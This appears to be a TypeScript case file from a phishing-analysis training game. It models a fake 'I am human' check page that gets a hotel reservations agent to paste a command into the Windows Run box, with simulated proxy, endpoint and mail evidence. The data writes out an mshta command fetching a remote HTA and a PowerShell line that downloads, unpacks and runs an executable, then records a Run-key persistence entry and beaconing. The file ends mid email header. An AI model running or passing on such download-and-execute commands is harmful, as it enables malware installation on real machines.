import type { PhishCase } from "../types";

/**
 * Round 9. A check page opened from a guest's message relayed by Tripsela to a hotel's reservations
 * mailbox. The Tripsela notification layout, the tripsela.com and mail.tripsela.com DNS / WHOIS blocks
 * and the MTA are the ones set by how-it-works and booking-card-page; the Velquard help page and its
 * velquard.net block are the ones set by portal-check-page.
 */
const HOST = "albumviewer-hub.com";
const PAGE = `https://${HOST}/a/7Rk2Pq`;
const ICON = `https://${HOST}/favicon.ico`;
const ALBUM = `https://${HOST}/a/7Rk2Pq/album`;
const PHOTO1 = `https://${HOST}/a/7Rk2Pq/p/01.jpg`;
const PHOTO2 = `https://${HOST}/a/7Rk2Pq/p/02.jpg`;
const RID = "07e285c080561cda";
/** Wave O: the button fetches the copied text and the steps from the page's own server at click time, as kits do, so the source holds neither. */
const CHECK = `https://${HOST}/a/7Rk2Pq/check?rid=${RID}`;
/** Wave R (R11 playtest): the page is a loader only; the check scripts are separate files on the page's own host, as on portal-check-page. */
const ORCH = `https://${HOST}/.vq/challenge/v3/orchestrate.js`;
const WIDGET = `https://${HOST}/.vq/challenge/v3/widget.js`;
const ORCH_BYTES = 32186;
const WIDGET_BYTES = 6348;
const INFO = `https://www.velquard.net/check-info?rid=${RID}`;
const NEXT = "pelmora-cdn.com";
const HTA = `https://${NEXT}/v/482913`;
const ZIP = `https://${NEXT}/d/qv.zip`;
const RUN_TEXT = `mshta ${HTA} # Velquard verification ID 482913`;
const PS_CMD =
  "\"C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -NoProfile -Command \"iwr " + ZIP +
  " -OutFile $env:APPDATA\\qv.zip; Expand-Archive $env:APPDATA\\qv.zip $env:APPDATA\\Qorvelt; & $env:APPDATA\\Qorvelt\\qvhost.exe\"";
const ZIP_SHA = "c91a341bd88164f2c329dab54f49b0878a45440927f9f9f982dca2c6af48880f";
const EXE_SHA = "2a9a37321b295be418a67057f8d7724de8ea89374a87e599ac079b458ee58021";
const EXE_SHA1 = "6f1c0e92b4d87a35e0c2f9b1a7d43e58c96b20fd";
const ZIP_BYTES = 3912604;
const EXE_BYTES = 9846272;
const BEACON = "203.0.113.32";

const U = "d.camacho";
const NB = "FH-NB-031";
const NB_IP = "10.31.4.31";
const U2 = "l.freitas";
const NB2 = "FH-NB-027";
const NB2_IP = "10.31.4.27";
const SID = "S-1-5-21-2847106395-1630742918-3391875260-1131";
const RUNMRU = `HKEY_CURRENT_USER\\${SID}\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU`;
const APPDATA = `C:\\Users\\${U}\\AppData\\Roaming`;
const RUNKEY = `HKEY_CURRENT_USER\\${SID}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run`;
const EDGE_159 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36 Edg/159.0.0.0";
const MSHTA_UA = "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 10.0; Win64; x64; Trident/7.0; .NET4.0C; .NET4.0E)";
const PS_UA = "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.26100.7462";

const REF = "TS-7305-2281";
const SUBJ = `New message from H. Varnek about reservation ${REF}`;
const MSGID = "<tsm.7305228114.5b0e7c2d94a1@mail.tripsela.com>";
const BOUNCE = "bounce+msg.7305228114@mail.tripsela.com";
const TENANT = "bec90e6e-f9f1-4b20-a98e-7bd2403e1ea3";
/** Wave S (R12 tier3): the tenant wraps links with Safe Links, so each click first reached the wrapper, which redirects. */
const safe = (ticks: string, sdata: string) => `https://eur02.safelinks.protection.outlook.com/?url=${encodeURIComponent(PAGE)}&data=05%7C02%7Creservas%40folhara.com%7C${NMID.replace(/-/g, "")}%7C${TENANT.replace(/-/g, "")}%7C0%7C0%7C${ticks}%7CUnknown%7CTWFpbGZsb3d8eyJFbXB0eU1hcGkiOnRydWV9%7C0%7C%7C%7C&sdata=${sdata}&reserved=0`;
const NMID = "f90c04ec-8cbd-4565-bc5f-08df55070142";
const TS_KEY =
  "MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAqOqNbrfCu9eYOczpzdIuciaKeJsqNoA+Z4hMF8jFixuXrqPWW2/oVr1pfVW+ci7YskbOz/BW5uDEB2h32a7wQezaLcYrWTDaFCric0uZUtJqR/DLxrXoZnmCQyt5C7EXY/Rpl27q2gf8szdvN8XPLJ76QpPC29rkOfWHSUEmh92BPfduatFOWuZLMyJLIVSrm95GvjT9VPYcRIOZf1ekwTneabUs5a2mat2Hvmod9owt5pV4czEEO+mCk8rt3GpDf/n0dBUm87nVcrFsWp8KjVuvzXgt/5M8zX6MNNCS92Nzl8ODcwW0BrrzpOr59U2Y/CM3wNANRfs/e95mLRPvcwIDAQAB";

const CLEAN = [
  { engine: "Arclight" },
  { engine: "Vigilo" },
  { engine: "Northwatch" },
  { engine: "Kestrel" },
  { engine: "Bastion" },
];
const VQ_CERT = {
  issuer: "DigiCert Global G2 TLS RSA SHA256 2020 CA1",
  subject: "CN=*.velquard.net, O=Velquard B.V., C=NL",
  san: ["*.velquard.net", "velquard.net"],
  notBefore: "2026-10-05",
  notAfter: "2027-04-22",
  ctFirstSeen: "2026-10-05",
};
const VQ = "AS64796 (Velquard B.V.)";
const PAGE_AS = "AS64791 (Brisavale Hosting LLC, US)";
const NEXT_AS = "AS64792 (Kestovar Networks SRL, RO)";

export const case_: PhishCase = {
  id: "guest-photos-page",
  title: "Verification page",
  channel: "web",
  level: "advanced",
  org: {
    name: "Folhara Hotels",
    sector: "Hotel group (three hotels on Madeira, central reservations office in Funchal)",
    country: "Portugal",
    size: "about 140 staff",
    mailPlatform: "Exchange Online (EU region); laptops managed with Intune and Microsoft Defender for Endpoint",
    domain: "folhara.com",
  },
  brief:
    "d.camacho (Reservations Agent, Funchal office, laptop FH-NB-031) reported the page below with the Report button in her browser at 09:38 (ticket INC-72315). Her words: " +
    "'I opened the photos link in a guest's message that came through Tripsela to the reservations mailbox this morning, and this check page came up. I did what the check asked and then the photos opened. " +
    "Then I remembered the news about verify-you-are-human pages and thought I had better report it. Is it all right, and do I need to do anything?' " +
    "Decide, mark what supports your decision and choose the response.",
  artifact: {
    kind: "web",
    url: PAGE,
    urlSpot: "s1",
    secure: true,
    tabTitle: "Security check",
    favicon: "A",
    theme: { page: "#f5f6f8", text: "#1f2933", font: "system" },
    arrivedFrom:
      "Reported from the user's own browser at 09:38. The analysis browser opened the same link from the reservations mailbox at 09:52; the page below is the first screen of that replay.",
    body: [
      { t: "h", inl: [{ t: "spot", spot: "s2", text: HOST }] },
      { t: "p", inl: [{ t: "spot", spot: "s3", text: "Before the page opens, we check that this visit comes from a person." }] },
      { t: "banner", spot: "s4", tone: "info", text: "Checking your browser before you continue" },
      { t: "form", spot: "s5", action: PAGE, fields: [], submit: "I am human", submitColor: "#2f3b48" },
      { t: "small", inl: [{ t: "spot", spot: "s6", text: `Reference ID: ${RID}` }] },
      { t: "small", inl: [{ t: "spot", spot: "s7", text: "Performance and security by" }, " ", { t: "link", spot: "s8", text: "Velquard", href: INFO }] },
    ],
    // Wave R (R11 playtest): a loader only, the same as portal-check-page once the host and the reference ID are masked.
    // What the button does lives in widget.js; the learner reads it in the URLs tool and sees what it did in the sandbox run.
    source: `<!-- saved by the analysis browser at 09:52 -->
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="robots" content="noindex, nofollow">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Security check</title>
<style>.vq-page{background:#f5f6f8;font-family:system-ui,sans-serif}.vq-card{max-width:520px;margin:12vh auto;padding:0 16px}.vq-small{font-size:12px;color:#6b7280}</style>
<script>window.__vq = { rid: "${RID}", host: "${HOST}", mode: "interactive", v: "3.41.2" };</script>
<script src="/.vq/challenge/v3/orchestrate.js" async></script>
<script src="/.vq/challenge/v3/widget.js" defer></script>
</head>
<body class="vq-page">
<main class="vq-card" id="vq-card">
  <h1>${HOST}</h1>
  <p>Before the page opens, we check that this visit comes from a person.</p>
  <div id="vq-status" role="status">Checking your browser before you continue</div>
  <div id="vq-widget" data-rid="${RID}"><button type="button" id="vq-box" disabled>I am human</button></div>
  <noscript><p>Enable JavaScript and cookies to continue.</p></noscript>
  <p class="vq-small">Reference ID: ${RID}</p>
  <p class="vq-small">Performance and security by <a href="${INFO}" rel="noopener">Velquard</a></p>
</main>
</body>
</html>`,
  },
  tools: {
    people: [
      { user: "d.camacho", role: "Reservations agent, Funchal office (reported the page)" },
      { user: "l.freitas", role: "Reservations agent, Funchal office" },
    ],
    urls: [
      {
        url: PAGE,
        finalUrl: ALBUM,
        finalTitle: "Photos",
        httpRequests: [
          { method: "GET", url: PAGE, status: 200, note: "text/html, 5,906 bytes; Server: nginx/1.24.0; cache-control: no-store" },
          { method: "GET", url: ORCH, status: 200, note: `application/javascript, ${ORCH_BYTES.toLocaleString("en-US")} bytes; Server: nginx/1.24.0` },
          { method: "GET", url: WIDGET, status: 200, note: `application/javascript, ${WIDGET_BYTES.toLocaleString("en-US")} bytes; Server: nginx/1.24.0` },
          { method: "GET", url: ICON, status: 200, note: "image/x-icon, 894 bytes; Server: nginx/1.24.0" },
          { method: "GET", url: CHECK, status: 200, note: "application/json, 318 bytes; Server: nginx/1.24.0; cache-control: no-store; sent when the sandbox pressed 'I am human'" },
          { method: "GET", url: ALBUM, status: 200, note: "text/html, 7,388 bytes; Server: nginx/1.24.0; sent 30 s after the sandbox pressed 'I am human'" },
          { method: "GET", url: PHOTO1, status: 200, note: "image/jpeg, 184,318 bytes" },
          { method: "GET", url: PHOTO2, status: 200, note: "image/jpeg, 163,781 bytes" },
        ],
        screenshotNote:
          `First screen (HTTP 200): the host name ${HOST}, 'Before the page opens, we check that this visit comes from a person.', 'Checking your browser before you continue', a dark 'I am human' button (greyed until widget.js had loaded), 'Reference ID: ${RID}' and 'Performance and security by Velquard'. ` +
          `The sandbox pressed 'I am human'. Requests sent on the click: 1 (GET /a/7Rk2Pq/check?rid=${RID}, answered with JSON fields ref, html and next). The card was then replaced by the html field: a panel 'Verification steps', '1. Press the Windows key and R together. 2. Press Ctrl and V. 3. Press Enter.', with the same reference ID. ` +
          "Thirty seconds later the page loaded /a/7Rk2Pq/album: two photos without text, a white folding shower seat on a tiled wall and an aluminium ramp over three steps at a front door. " +
          `Browser API calls recorded in the session: fetch 1, crypto.subtle.digest 0, canvas toDataURL 0, form submit 0, navigator.clipboard 1 (writeText, the ref field of the JSON reply), document.execCommand 0. Clipboard at the end of the session: '${RUN_TEXT}'. ` +
          `Downloads: none. Processes started on the sandbox host outside the browser: none. Hosts contacted: ${HOST}.`,
      },
      {
        url: ORCH,
        finalUrl: ORCH,
        finalTitle: "orchestrate.js",
        httpRequests: [{ method: "GET", url: ORCH, status: 200, note: `application/javascript, ${ORCH_BYTES.toLocaleString("en-US")} bytes; Server: nginx/1.24.0; etag: "6751c3a2-7dba"` }],
        screenshotNote:
          "The browser shows minified JavaScript. First line: '/*! Velquard challenge v3.41.2 */'. Names are one or two letters; most strings are read from a table of 96 entries through one decoder function. " +
          "Text search of the file: 'clipboard' 0, 'execCommand' 0, 'fetch' 0, 'crypto.subtle.digest' 1, 'toDataURL' 1, 'atob' 2.",
      },
      {
        url: WIDGET,
        finalUrl: WIDGET,
        finalTitle: "widget.js",
        httpRequests: [{ method: "GET", url: WIDGET, status: 200, note: `application/javascript, ${WIDGET_BYTES.toLocaleString("en-US")} bytes; Server: nginx/1.24.0; etag: "6751c3a2-18cc"` }],
        screenshotNote:
          "The browser shows minified JavaScript. First line: '/*! Velquard widget v3.41.2 */'. Names are one or two letters; most strings are read from a table of 61 entries through one decoder function. " +
          "Text search of the file: 'clipboard' 0, 'execCommand' 0, 'fetch' 1, 'requestSubmit' 0, 'innerHTML' 1, 'atob' 2, 'vq-box' 1.",
      },
      {
        url: HTA,
        finalUrl: HTA,
        finalTitle: "(no title)",
        httpRequests: [{ method: "GET", url: HTA, status: 200, note: "application/hta, 2,846 bytes; Server: nginx" }],
        screenshotNote:
          `The browser shows the response as text: an HTML application of 2,846 bytes, an <HTA:APPLICATION> element and one <script language="VBScript"> block. Text search of the file: 'powershell.exe' 1, '${NEXT}/d/qv.zip' 1, 'window.close' 1.`,
      },
      {
        url: ZIP,
        finalUrl: ZIP,
        httpRequests: [{ method: "GET", url: ZIP, status: 200, note: `application/zip; Content-Disposition: attachment; filename="qv.zip"; ${ZIP_BYTES.toLocaleString("en-US")} bytes; Server: nginx` }],
        screenshotNote:
          `The response is a file download. The browser saved qv.zip (${ZIP_BYTES.toLocaleString("en-US")} bytes, SHA-256 ${ZIP_SHA}). Archive entries: qvhost.exe (${EXE_BYTES.toLocaleString("en-US")} bytes, SHA-256 ${EXE_SHA}, SHA-1 ${EXE_SHA1}). ` +
          "Static read of qvhost.exe: PE32+ executable for x64, GUI subsystem, compiled 2026-12-02 14:31:07 UTC; certificate table (security directory) empty, so the file carries no Authenticode signature; version information CompanyName 'Qorvelt Software', FileDescription 'Qorvelt Host', ProductVersion 2.4.1.0. The sandbox browser does not run downloaded files.",
      },
      {
        url: INFO,
        finalUrl: INFO,
        finalTitle: "Why did I see a check page? | Velquard",
        httpRequests: [{ method: "GET", url: INFO, status: 200, note: "text/html, 24 KB; Server: velquard" }],
        screenshotNote:
          "A help page on www.velquard.net: 'The site you opened uses Velquard to filter automated traffic. A check page shows the address of that site, a reference ID and at most one button. " +
          "It sends its answer back to the site you opened and then loads it. Questions about a check page go to the site you were visiting; quote the reference ID.'",
      },
    ],
    domains: [
      {
        domain: HOST,
        registered: "2026-12-04",
        registrar: "NameCheap, Inc.",
        registrant: "REDACTED FOR PRIVACY",
        nameServers: ["dns1.registrar-servers.com", "dns2.registrar-servers.com"],
        a: ["198.51.100.86"],
        asn: PAGE_AS,
        reputation: [
          { engine: "Arclight" },
          { engine: "Vigilo" },
          { engine: "Northwatch" },
          { engine: "Kestrel" },
          { engine: "Bastion" },
        ],
        categories: ["Photo sharing"],
        firstSeen: "2026-12-05", lastSeen: "2026-12-08",
        cert: {
          issuer: "Let's Encrypt YR2",
          subject: `CN=${HOST}`,
          san: [HOST, `www.${HOST}`],
          notBefore: "2026-12-04T16:37:52Z",
          notAfter: "2027-03-04T16:37:51Z",
          ctFirstSeen: "2026-12-04",
        },
      },
      {
        domain: NEXT,
        registered: "2026-12-03",
        registrar: "Hostinger Operations, UAB",
        registrant: "REDACTED FOR PRIVACY",
        nameServers: ["ns1.dns-parking.com", "ns2.dns-parking.com"],
        a: ["203.0.113.31"],
        asn: NEXT_AS,
        reputation: [
          { engine: "Arclight" },
          { engine: "Vigilo" },
          { engine: "Northwatch" },
          { engine: "Kestrel" },
          { engine: "Bastion" },
        ],
        categories: ["Uncategorized"],
        firstSeen: "2026-12-04", lastSeen: "2026-12-08",
        cert: {
          issuer: "Let's Encrypt YR1",
          subject: `CN=${NEXT}`,
          san: [NEXT],
          notBefore: "2026-12-03T21:05:14Z",
          notAfter: "2027-03-03T21:05:13Z",
          ctFirstSeen: "2026-12-03",
        },
      },
      {
        domain: "velquard.net",
        registered: "2013-06-04",
        registrar: "CSC Corporate Domains, Inc.",
        registrant: "Velquard B.V.",
        nameServers: ["ns1.velquard.net", "ns2.velquard.net"],
        a: ["203.0.113.192"],
        asn: VQ,
        lastSeen: "2026-12-08", reputation: CLEAN,
        categories: ["Content delivery networks", "Information technology"],
        firstSeen: "2013-07-19",
        cert: VQ_CERT,
      },
      {
        domain: "tripsela.com",
        registered: "2011-04-12",
        registrar: "CSC Corporate Domains, Inc.",
        registrant: "Tripsela Travel AB",
        nameServers: ["ns-a1.tripsela.com", "ns-a2.tripsela.com"],
        mx: ["10 mx1.tripsela.com", "20 mx2.tripsela.com"],
        spf: "v=spf1 include:_spf.tripsela.com -all",
        dmarc: "v=DMARC1; p=reject; rua=mailto:dmarc-reports@tripsela.com",
        a: ["192.0.2.172"],
        asn: "AS64723 (Tripsela Travel AB, SE)",
        firstSeen: "2011-04-15", lastSeen: "2026-12-08", reputation: CLEAN,
        categories: ["Travel"],
        cert: {
          issuer: "Sectigo Public Server Authentication CA OV R36",
          subject: "CN=*.tripsela.com, O=Tripsela Travel AB, C=SE",
          san: ["*.tripsela.com", "tripsela.com"],
          notBefore: "2026-10-19",
          notAfter: "2027-05-06",
          ctFirstSeen: "2026-10-19",
        },
      },
      {
        domain: "mail.tripsela.com",
        mx: ["10 mx1.tripsela.com"],
        spf: "v=spf1 ip4:192.0.2.118 ip4:192.0.2.119 -all",
        dkim: [{ selector: "ts2026", record: `v=DKIM1; k=rsa; p=${TS_KEY}` }],
        asn: "AS64723 (Tripsela Travel AB, SE)",
        firstSeen: "2011-04-15", lastSeen: "2026-12-08", reputation: CLEAN,
        categories: ["Travel", "Email (transactional)"],
      },
    ],
    ips: [
      {
        ip: "198.51.100.86",
        asn: "AS64791 (Brisavale Hosting LLC)",
        country: "United States",
        category: "Hosting", sharedDomains: 1, reputation: [
          { engine: "Arclight" },
          { engine: "Vigilo" },
          { engine: "Northwatch", note: "Hosting range" },
          { engine: "Kestrel" },
          { engine: "Bastion" },
        ],
      },
      {
        ip: "203.0.113.31",
        asn: "AS64792 (Kestovar Networks SRL)",
        country: "Romania",
        category: "Hosting", sharedDomains: 1, reputation: [
          { engine: "Arclight" },
          { engine: "Vigilo" },
          { engine: "Northwatch" },
          { engine: "Kestrel" },
          { engine: "Bastion" },
        ],
      },
      {
        ip: BEACON,
        asn: "AS64792 (Kestovar Networks SRL)",
        country: "Romania",
        category: "Hosting", sharedDomains: 0, reputation: [
          { engine: "Arclight" },
          { engine: "Vigilo" },
          { engine: "Northwatch", note: "Hosting range; first seen 2026-12-06" },
          { engine: "Kestrel" },
          { engine: "Bastion" },
        ],
      },
      { ip: "192.0.2.118", asn: "AS64723 (Tripsela Travel AB)", country: "Sweden", rdns: "mta-out-02.mail.tripsela.com", category: "Email (transactional)", sharedDomains: 0, reputation: CLEAN },
    ],
    proxyTz: "WET (UTC+0)",
    // Wave O (specialist R9): one proxy mode for this company. The gateway client tunnels every application's traffic;
    // HTTPS to a named host is decrypted and logged per request, a TLS connection to a bare IP address is passed through
    // and logged once per connection as CONNECT with no request details (no user agent). Byte counts include response headers.
    proxySource: "Web proxy: cloud secure web gateway, client in tunnel mode on every managed laptop (HTTPS to named hosts is decrypted and logged per request; a TLS connection to a bare IP address is passed through and logged once per connection as CONNECT, without request details; received bytes include the response headers; endpoint events show the real destination address)",
    proxyLogs: [
      { spot: "e49", time: "2026-12-08 08:47:20", user: U2, host: NB2, clientIp: NB2_IP, method: "GET", url: safe("639008177006615022", "Lp3Wq8Zr1Kt6Vn9Bx4Hc7Md2Ys5Ga0Fe8Uj3Oi6Ns1E%3D"), status: 302, bytes: 611, location: PAGE, action: "allowed", userAgent: EDGE_159, category: "Web-based Email" },
      { spot: "e1", time: "2026-12-08 08:47:21", user: U2, host: NB2, clientIp: NB2_IP, method: "GET", url: PAGE, status: 200, bytes: 6148, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e2", time: "2026-12-08 08:47:21", user: U2, host: NB2, clientIp: NB2_IP, method: "GET", url: ICON, status: 200, bytes: 1108, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e47", time: "2026-12-08 08:47:21", user: U2, host: NB2, clientIp: NB2_IP, method: "GET", url: ORCH, status: 200, bytes: ORCH_BYTES + 271, referer: PAGE, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e48", time: "2026-12-08 08:47:22", user: U2, host: NB2, clientIp: NB2_IP, method: "GET", url: WIDGET, status: 200, bytes: WIDGET_BYTES + 266, referer: PAGE, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e40", time: "2026-12-08 08:53:17", user: U, host: NB, clientIp: NB_IP, method: "GET", url: safe("639008180979124486", "Tg6Hb1Ny4Qm9Ws2Kc7Pz3Lv8Xd5Ra0Je6Uf1Io4Mt9C%3D"), status: 302, bytes: 611, location: PAGE, action: "allowed", userAgent: EDGE_159, category: "Web-based Email" },
      { spot: "e3", time: "2026-12-08 08:53:18", user: U, host: NB, clientIp: NB_IP, method: "GET", url: PAGE, status: 200, bytes: 6141, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e4", time: "2026-12-08 08:53:18", user: U, host: NB, clientIp: NB_IP, method: "GET", url: ICON, status: 200, bytes: 1104, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e45", time: "2026-12-08 08:53:18", user: U, host: NB, clientIp: NB_IP, method: "GET", url: ORCH, status: 200, bytes: ORCH_BYTES + 262, referer: PAGE, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e46", time: "2026-12-08 08:53:19", user: U, host: NB, clientIp: NB_IP, method: "GET", url: WIDGET, status: 200, bytes: WIDGET_BYTES + 259, referer: PAGE, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e39", time: "2026-12-08 08:53:31", user: U, host: NB, clientIp: NB_IP, method: "GET", url: CHECK, status: 200, bytes: 539, referer: PAGE, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e5", time: "2026-12-08 08:53:53", user: U, host: NB, clientIp: NB_IP, method: "GET", url: HTA, status: 200, bytes: 3064, action: "allowed", userAgent: MSHTA_UA, category: "Uncategorized" },
      { spot: "e6", time: "2026-12-08 08:53:56", user: U, host: NB, clientIp: NB_IP, method: "GET", url: ZIP, status: 200, bytes: ZIP_BYTES + 257, action: "allowed", userAgent: PS_UA, category: "Uncategorized" },
      { spot: "e7", time: "2026-12-08 08:54:01", user: U, host: NB, clientIp: NB_IP, method: "GET", url: ALBUM, status: 200, bytes: 7604, referer: PAGE, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e8", time: "2026-12-08 08:54:01", user: U, host: NB, clientIp: NB_IP, method: "GET", url: PHOTO1, status: 200, bytes: 184512, referer: ALBUM, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e9", time: "2026-12-08 08:54:02", user: U, host: NB, clientIp: NB_IP, method: "GET", url: PHOTO2, status: 200, bytes: 163977, referer: ALBUM, action: "allowed", userAgent: EDGE_159, category: "Photo sharing" },
      { spot: "e10", time: "2026-12-08 08:54:03", user: U, host: NB, clientIp: NB_IP, method: "CONNECT", url: `${BEACON}:443`, status: 200, bytes: 4218, requestBytes: 1306, action: "allowed", category: "Uncategorized" },
      { spot: "e11", time: "2026-12-08 08:56:04", user: U, host: NB, clientIp: NB_IP, method: "CONNECT", url: `${BEACON}:443`, status: 200, bytes: 611, requestBytes: 498, action: "allowed", category: "Uncategorized" },
      { spot: "e12", time: "2026-12-08 08:58:05", user: U, host: NB, clientIp: NB_IP, method: "CONNECT", url: `${BEACON}:443`, status: 200, bytes: 607, requestBytes: 498, action: "allowed", category: "Uncategorized" },
    ],
    endpointEvents: {
      source: `Microsoft Defender for Endpoint: device timelines of ${NB} and ${NB2}, 2026-12-08 08:25 to 09:50 (repeat connections of one process to one address after its first three are folded; Records counts them), and RunMRU registry changes on both devices in the last 30 days (DeviceRegistryEvents)`,
      tz: "WET (UTC+0)",
      rows: [
        { spot: "e13", time: "2026-11-19 10:12:44", host: NB, user: U, kind: "registry", action: "RegistryValueSet", process: "explorer.exe", registryKey: RUNMRU, registryValueName: "a", registryValueData: "\\\\fh-fs01\\Reservas\\1" },
        { spot: "e14", time: "2026-12-08 08:30:05", host: NB2, user: U2, kind: "process", action: "ProcessCreated", process: "msedge.exe", parent: "explorer.exe", commandLine: "\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\"" },
        { spot: "e15", time: "2026-12-08 08:31:12", host: NB, user: U, kind: "process", action: "ProcessCreated", process: "OUTLOOK.EXE", parent: "explorer.exe", commandLine: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\"" },
        { spot: "e16", time: "2026-12-08 08:31:47", host: NB, user: U, kind: "process", action: "ProcessCreated", process: "msedge.exe", parent: "explorer.exe", commandLine: "\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\"" },
        { spot: "e17", time: "2026-12-08 08:47:21", host: NB2, user: U2, kind: "network", action: "ConnectionSuccess", process: "msedge.exe", remote: "198.51.100.86:443" },
        { spot: "e18", time: "2026-12-08 08:49:10", host: NB2, user: U2, kind: "process", action: "ProcessCreated", process: "EXCEL.EXE", parent: "explorer.exe", commandLine: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"C:\\Users\\l.freitas\\Documents\\Occupancy December 2026.xlsx\"" },
        { spot: "e19", time: "2026-12-08 08:53:18", host: NB, user: U, kind: "network", action: "ConnectionSuccess", process: "msedge.exe", remote: "198.51.100.86:443" },
        { spot: "e20", time: "2026-12-08 08:53:52", host: NB, user: U, kind: "registry", action: "RegistryValueSet", process: "explorer.exe", registryKey: RUNMRU, registryValueName: "b", registryValueData: `${RUN_TEXT}\\1` },
        { spot: "e21", time: "2026-12-08 08:53:52", host: NB, user: U, kind: "registry", action: "RegistryValueSet", process: "explorer.exe", registryKey: RUNMRU, registryValueName: "MRUList", registryValueData: "ba" },
        { spot: "e22", time: "2026-12-08 08:53:52", host: NB, user: U, kind: "process", action: "ProcessCreated", process: "mshta.exe", parent: "explorer.exe", commandLine: `"C:\\WINDOWS\\system32\\mshta.exe" ${HTA} # Velquard verification ID 482913`, path: "C:\\Windows\\System32\\mshta.exe" },
        { spot: "e23", time: "2026-12-08 08:53:53", host: NB, user: U, kind: "network", action: "ConnectionSuccess", process: "mshta.exe", remote: "203.0.113.31:443" },
        { spot: "e24", time: "2026-12-08 08:53:55", host: NB, user: U, kind: "process", action: "ProcessCreated", process: "powershell.exe", parent: "mshta.exe", commandLine: PS_CMD },
        { spot: "e25", time: "2026-12-08 08:53:56", host: NB, user: U, kind: "network", action: "ConnectionSuccess", process: "powershell.exe", remote: "203.0.113.31:443" },
        { spot: "e26", time: "2026-12-08 08:53:58", host: NB, user: U, kind: "file", action: "FileCreated", process: "powershell.exe", path: `${APPDATA}\\qv.zip`, sha256: ZIP_SHA },
        { spot: "e27", time: "2026-12-08 08:53:59", host: NB, user: U, kind: "file", action: "FileCreated", process: "powershell.exe", path: `${APPDATA}\\Qorvelt\\qvhost.exe`, sha256: EXE_SHA },
        { spot: "e28", time: "2026-12-08 08:54:00", host: NB, user: U, kind: "process", action: "ProcessCreated", process: "qvhost.exe", parent: "powershell.exe", commandLine: `"${APPDATA}\\Qorvelt\\qvhost.exe"`, path: `${APPDATA}\\Qorvelt\\qvhost.exe`, sha256: EXE_SHA },
        { spot: "e29", time: "2026-12-08 08:54:03", host: NB, user: U, kind: "network", action: "ConnectionSuccess", process: "qvhost.exe", remote: `${BEACON}:443` },
        { spot: "e42", time: "2026-12-08 08:54:06", host: NB, user: U, kind: "registry", action: "RegistryValueSet", process: "qvhost.exe", registryKey: RUNKEY, registryValueName: "QorveltHost", registryValueData: `"${APPDATA}\\Qorvelt\\qvhost.exe" /bg` },
        { spot: "e30", time: "2026-12-08 08:56:04", host: NB, user: U, kind: "network", action: "ConnectionSuccess", process: "qvhost.exe", remote: `${BEACON}:443` },
        { spot: "e31", time: "2026-12-08 08:58:05", host: NB, user: U, kind: "network", action: "ConnectionSuccess", process: "qvhost.exe", remote: `${BEACON}:443` },
        { spot: "e43", time: "2026-12-08 09:02:18", host: NB, user: U, kind: "process", action: "ProcessCreated", process: "EXCEL.EXE", parent: "explorer.exe", commandLine: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"C:\\Users\\d.camacho\\Documents\\Reservas Dezembro 2026.xlsx\"" },
      ],
    },
    mailboxSearch: {
      tz: "WET (UTC+0)",
      rows: [
        { spot: "e32", time: "2026-12-04 09:02:17", recipient: "contabilidade@folhara.com", sender: "invoices@tripsela.com", subject: "Tripsela commission invoice TSI-2026-11-48213 for Folhara Hotels", status: "Delivered", messageId: "<tsi.2026114821.0d93b6e17a4c@mail.tripsela.com>" },
        { spot: "e33", time: "2026-12-05 21:14:52", recipient: "reservas@folhara.com", sender: "bookings@tripsela.com", subject: `New booking ${REF}: Folhara Funchal, 28 Dec 2026 to 2 Jan 2027`, status: "Delivered", messageId: "<tsb.7305228102.e41a9c5d07b3@mail.tripsela.com>" },
        { spot: "e34", time: "2026-12-08 08:41:09", recipient: "reservas@folhara.com", sender: "messages@tripsela.com", subject: SUBJ, status: "Delivered", messageId: MSGID, open: "m1" },
      ],
      messages: [
        {
          id: "m1",
          from: "\"H. Varnek via Tripsela\" <messages@tripsela.com>",
          to: "reservas@folhara.com",
          date: "Tue, 8 Dec 2026 08:41:06 +0000",
          subject: SUBJ,
          rawHeaders: `Received: from PAXPR02MB7714.eurprd02.prod.outlook.com (::1) by
 AS2PR02MB9408.eurprd02.prod.outlook.com with HTTPS; Tue, 8 Dec 2026 08:41:09
 +0000
Received: from DU2P250CA0017.EURP250.PROD.OUTLOOK.COM (2603:10a6:10:3cc::9)
 by PAXPR02MB7714.eurprd02.prod.outlook.com (2603:10a6:102:24e::9) with
 Microsoft SMTP Server (version=TLS1_2,
 cipher=TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384) id 15.20.10421.14; Tue, 8 Dec
 2026 08:41:09 +0000
Received: from DU2PEPF00028D0B.eurprd02.prod.outlook.com
 (2603:10a6:10:3cc:cafe::5a) by DU2P250CA0017.outlook.office365.com
 (2603:10a6:10:3cc::9) with Microsoft SMTP Server (version=TLS1_3,
